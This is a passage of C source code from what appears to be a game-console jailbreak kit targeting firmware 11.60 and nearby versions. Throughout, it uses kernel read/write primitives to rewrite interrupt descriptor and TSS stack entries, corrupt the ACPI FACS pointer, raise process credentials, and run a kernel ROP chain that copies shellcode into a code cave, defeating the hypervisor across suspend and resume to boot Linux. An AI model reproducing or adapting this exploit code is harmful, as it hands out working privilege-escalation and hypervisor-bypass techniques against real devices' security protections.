              (uint16_t)(saved_gate_lo >> 16), 6, &gate_lo, &gate_hi);
  if (gate_hi != saved_gate_hi)
    return -3;

  memset(staged, 0, sizeof(staged));
  memcpy(staged, break_hv_bin, break_hv_bin_len);
  kwrite(resume_cave + CAVE_AP_SOURCE_OFF, staged, sizeof(staged));
  for (size_t checked = 0; checked < sizeof(staged);
       checked += sizeof(verify)) {
    kread(resume_cave + CAVE_AP_SOURCE_OFF + checked, verify, sizeof(verify));
    if (memcmp(verify, staged + checked, sizeof(verify)) != 0)
      return -4;
  }

  if (build_arm(arm, arm_va, hook_target, tss_ist_slot(tss_base, 0, 6),
                handler_va + STACK_TOP_OFF) ||
      build_handler(handler, handler_va, resume_cave, db_gate, saved_gate_lo,
                    cr3))
    return -5;

  kwrite(arm_va, arm, sizeof(arm));
  kwrite(handler_va, handler, sizeof(handler));
  kread(arm_va, verify, sizeof(verify));
  if (memcmp(verify, arm, sizeof(verify)) != 0)
    return -6;
  kread(handler_va, verify, sizeof(verify));
  if (memcmp(verify, handler, sizeof(verify)) != 0)
    return -6;

  for (int cpu = 1; cpu < NCPU; cpu++) {
    uint64_t va =
        resume_cave + CAVE_FALLBACKS_OFF + (uint64_t)(cpu - 1) * FALLBACK_SIZE;
    if (build_passthrough(fallback, va))
      return -7;
    kwrite(va, fallback, sizeof(fallback));
    kread(va, verify, sizeof(fallback));
    if (memcmp(verify, fallback, sizeof(fallback)) != 0)
      return -7;
  }

  kwrite64(resume_cave + CAVE_SAVE_OFF + SAVE_GATE_LO, saved_gate_lo);
  kwrite64(resume_cave + CAVE_SAVE_OFF + SAVE_GATE_HI, saved_gate_hi);
  for (int cpu = 0; cpu < NCPU; cpu++)
    kwrite64(resume_cave + CAVE_SAVE_OFF + SAVE_ISTS + (uint64_t)cpu * 8,
             saved_ist[cpu]);
  kwrite64(resume_cave + CAVE_SAVE_OFF + SAVE_STATE, STATE_ARMED);
  if (kread64(resume_cave + CAVE_SAVE_OFF + SAVE_STATE) != STATE_ARMED)
    return -8;

  kwrite64(tss_ist_slot(tss_base, 0, 6), arm_va + STACK_TOP_OFF);
  for (int cpu = 1; cpu < NCPU; cpu++) {
    uint64_t top = resume_cave + CAVE_FALLBACKS_OFF +
                   (uint64_t)(cpu - 1) * FALLBACK_SIZE + STACK_TOP_OFF;
    kwrite64(tss_ist_slot(tss_base, cpu, 6), top);
  }
  for (int cpu = 0; cpu < NCPU; cpu++) {
    uint64_t want = cpu == 0 ? arm_va + STACK_TOP_OFF
                             : resume_cave + CAVE_FALLBACKS_OFF +
                                   (uint64_t)(cpu - 1) * FALLBACK_SIZE +
                                   STACK_TOP_OFF;
    if (kread64(tss_ist_slot(tss_base, cpu, 6)) != want) {
      if (restore_ists(tss_base, saved_ist)) {
        notify("11.60 IST6 rollback readback failed; cold reboot required\n");
        return -10;
      }
      kwrite64(resume_cave + CAVE_SAVE_OFF + SAVE_STATE, 0);
      if (kread64(resume_cave + CAVE_SAVE_OFF + SAVE_STATE) != 0) {
        notify("11.60 carrier-state rollback failed; cold reboot required\n");
        return -10;
      }
      return -9;
    }
  }

  if (linux_i.kit_type == KIT_RETAIL_PRO)
    pro_progress("7-pre-arm-dr0");
  arm_dr0_and_return(db_gate, gate_lo, arm_va + CAVE_ARM_CTX_OFF,
                     arm_va + CAVE_ARM_CONT_OFF + 6 * sizeof(uint64_t));
  if (linux_i.kit_type == KIT_RETAIL_PRO)
    pro_progress("8-arm-returned-SUCCESS");
  return 0;
}

static int build_sx_rop(uint64_t ist, size_t shellcode_len) {
  /* Wake ROP: UART 'R', memcpy shellcode into KERNEL_CODE_CAVE, UART 'M',
   * then jump to it.  Runs inside #GP handler (IST7). */
  uint64_t uart_tx = dmap + 0xC1010104ULL;
  uint64_t uart_store =
      env_offset.GAD_STORE_RDI_EAX_RET
          ? kg(env_offset.GAD_STORE_RDI_EAX_RET)
          : kg(env_offset.GAD_STORE_RDI_RAX_RET);
  uint64_t rop[24] = {0};
  uint64_t *p = rop;
  /* 'R' — wake chain reached */
  *p++ = kg(env_offset.GAD_POP_RDI_RET);
  *p++ = uart_tx;
  *p++ = kg(env_offset.GAD_POP_RAX_RET);
  *p++ = 'R';
  *p++ = uart_store;
  /* memcpy(KERNEL_CODE_CAVE, shellcode_src, len) */
  *p++ = kg(env_offset.GAD_POP_RDI_RET);
  *p++ = kg(env_offset.KERNEL_CODE_CAVE);
  *p++ = kg(env_offset.GAD_POP_RSI_RET);
  *p++ = kernel_cave_shellcode;
  *p++ = kg(env_offset.GAD_POP_RDX_RET);
  *p++ = shellcode_len;
  *p++ = kg(env_offset.FUN_MEMCPY);
  /* 'M' — memcpy done */
  *p++ = kg(env_offset.GAD_POP_RDI_RET);
  *p++ = uart_tx;
  *p++ = kg(env_offset.GAD_POP_RAX_RET);
  *p++ = 'M';
  *p++ = uart_store;
  /* jump to cave */
  *p++ = kg(env_offset.KERNEL_CODE_CAVE);
  kwrite(ist + 0x1000, rop, (size_t)((uint8_t *)p - (uint8_t *)rop));
  return 0;
}

static void setidt(int vector, uint64_t handler, int ist) {
  struct gate_descriptor gate = {0};
  gate.gd_looffset = handler;
  gate.gd_selector = GSEL(GCODE_SEL, SEL_KPL);
  gate.gd_ist = ist;
  gate.gd_type = SDT_SYSIGT;
  gate.gd_dpl = SEL_KPL;
  gate.gd_p = 1;
  gate.gd_hioffset = handler >> 16;
  kwrite(kg(env_offset.IDT) + (uint64_t)vector * sizeof(struct gate_descriptor),
         &gate, sizeof(gate));
}

int hv_defeat_1160(void *shellcode_kernel, size_t shellcode_kernel_len) {
  uint64_t resume_cave, sx_ist, facs;
  uint64_t zeroes[16] = {0};
  int rc;

  if (shellcode_kernel == NULL || !offsets_present()) {
    notify("11.60 offsets/raw firmware gate failed; refusing to arm\n");
    return -1;
  }
  if (validate_wake_cave(shellcode_kernel_len)) {
    notify("11.60 wake blob/cave mapping validation failed\n");
    return -1;
  }

  facs = kread64(kg(env_offset.ACPIGBL_FACS));
  if ((facs >> 48) != 0xffffULL) {
    notify("11.60 AcpiGbl_FACS validation failed; refusing to arm\n");
    return -1;
  }

  kernel_set_ucred_authid(getpid(), 0x4800000000000007ULL);
  if (pin_to_tss0() || sceKernelGetCurrentCpu() != 15) {
    notify("11.60 could not pin scheduler CPU 15 / TSS slot zero\n");
    return -1;
  }
  if (fw >= 0x1000 && fw < 0x1100)
    notify("10.xx pinned to CPU 15 (TSS slot zero)\n");

  if (walk_page(dmap + AP_PAYLOAD_PAGE, 1)) {
    notify("11.60 startup-AP carrier page is not executable\n");
    return -1;
  }

  /* The wake blob runs on this page while it copies Linux into the cave, so
   * staging took it and checked it, and the page under it, before it wrote
   * anything.  See take_sx_stack_page_1160. */
  sx_ist = pa_to_dmap(sx_stack_page_1160());
  if (sx_ist == dmap || build_sx_rop(sx_ist, shellcode_kernel_len))
    return -1;
  if (fw >= 0x1000 && fw < 0x1100)
    notify("10.xx #SX ROP chain built\n");

  resume_cave = kg(env_offset.DATA_CAVE);
  if (kread64(resume_cave + CAVE_SAVE_OFF + SAVE_STATE) != 0) {
    notify("11.60 resume carrier has stale state; cold reboot required\n");
    return -1;
  }
  kwrite(resume_cave + CAVE_ORACLE_OFF, zeroes, sizeof(zeroes));
  kwrite(resume_cave + CAVE_STASH_OFF, zeroes, sizeof(zeroes));

  rc = arm_startup_carrier(resume_cave);
  if (rc) {
    notify("11.60 startup-AP carrier refused to arm (%d)\n", rc);
    return -1;
  }
  if (fw >= 0x1000 && fw < 0x1100)
    notify("10.xx startup-AP carrier armed\n");

  kwrite64(kg(env_offset.COMMON_TSS) + TSS_IST(7), sx_ist + 0x1000);
  /* #GP and #SX use a six-qword IST frame, so the final pivot
   * (add rsp,0x28; pop rbp; ret) advances all 0x30 bytes before entering the
   * ROP chain. The no-pop pivot above is only for the #DB startup carrier,
   * which has no error code.  IST7 is only set for TSS slot 0 (BSP); the
   * vector-14 (#PF) gate for 8.xx/9.xx is installed by the carrier's ROP
   * during resume so it is never armed during suspend. */
  setidt(13, kg(env_offset.GAD_ADD_RSP_28_POP_RBP_RET), 7);
  setidt(30, kg(env_offset.GAD_ADD_RSP_28_POP_RBP_RET), 7);
  /* All firmwares: facs-8 mangle → non-canonical → #GP → vector 13 (IST7).
   * No vector 14 needed; 8.x/9.x use the same #GP path as 10.x+. */
  if (fw >= 0x0800)
    notify("%04x IST7 + IDT #GP set\n", fw);

#if defined(TEN60_CALL_HOOK)
  if (fw == 0x1060 && env_offset.HOOK_ACPI_WAKEUP_MACHDEP) {
    /* Debug only: this .text write triggers the 10.60 NPF that terminates the
     * hypervisor before suspend (00:34:31). Kept for A/B runs. */
    uint8_t patched_call[5];
    patched_call[0] = 0xE8;
    int64_t rel = (int64_t)(ktext + env_offset.KERNEL_CODE_CAVE) -
                  (int64_t)(ktext + env_offset.HOOK_ACPI_WAKEUP_MACHDEP + 5);
    *((int32_t *)&patched_call[1]) = (int32_t)rel;
    kwrite(ktext + env_offset.HOOK_ACPI_WAKEUP_MACHDEP, patched_call,
           sizeof(patched_call));
    notify("10.60 acpi_wakeup_machdep CALL hook patched at ktext+0x%llx\n",
           (unsigned long long)env_offset.HOOK_ACPI_WAKEUP_MACHDEP);
  } else
#endif
  {
    /* FACS trigger: facs-8 shifts the FWV store into the HIGH dword of the
     * pointer, producing a non-canonical address → #GP(0) → vector 13 (IST7).
     * Proven on all firmwares 8.x through 13.x. */
    kwrite64(kg(env_offset.ACPIGBL_FACS), kg(env_offset.ACPIGBL_FACS) - 8);
  }

  notify("%04x Linux wake chain armed\n", fw);

  /* Pre-suspend wake-path rehearsal. Touch /mnt/usb0/rehearse.txt to enable.
   * Builds a non-canonical pointer exactly like the wake-time FWV-clear
   * leaves behind and touches it from kernel context (copyout memcpy):
   * #GP(0) -> vector 13 -> IST7 pivot -> sx_rop 'R' -> cave memcpy 'M' ->
   * blob main [BLOB-UP] -> boot_linux. If this boots Linux here, the whole
   * wake delivery path works on this machine and the S3 wake failure is
   * elsewhere (HV at wake / DR restore / FWV-clear not reached).
   * Outcomes on serial:
   *   'R','M','[BLOB-UP]' + Linux boot -> path OK, HV innocent
   *   silence + console dies           -> #GP fatal under this HV (intercept)
   *   "REHEARSE RETURNED"              -> #GP swallowed/reinjected elsewhere
   */
  {
    FILE *rf = fopen("/mnt/usb0/rehearse.txt", "r");
    if (rf) {
      uint64_t cur, fake;
      uint32_t dummy = 0;
      fclose(rf);
      cur = kread64(kg(env_offset.ACPIGBL_FACS));
      fake = (cur & 0xFFFFFFFFULL) | 0x0008ULL << 48; /* non-canonical */
      uart_puts("REHEARSE: touching poisoned FACS ptr now\n");
      kernel_copyout((intptr_t)(fake + 0xC), &dummy, 4);
      uart_puts("REHEARSE: RETURNED - #GP never reached sx_rop\n");
      notify("REHEARSE returned: #GP did not hit vector 13!\n");
    }
  }
  return 0;
}

/* arm_pf_vector_1160 removed: facs-8 mangle → non-canonical → #GP on all
 * firmwares, caught by vector 13 (IST7). No vector 14 redirect needed. */
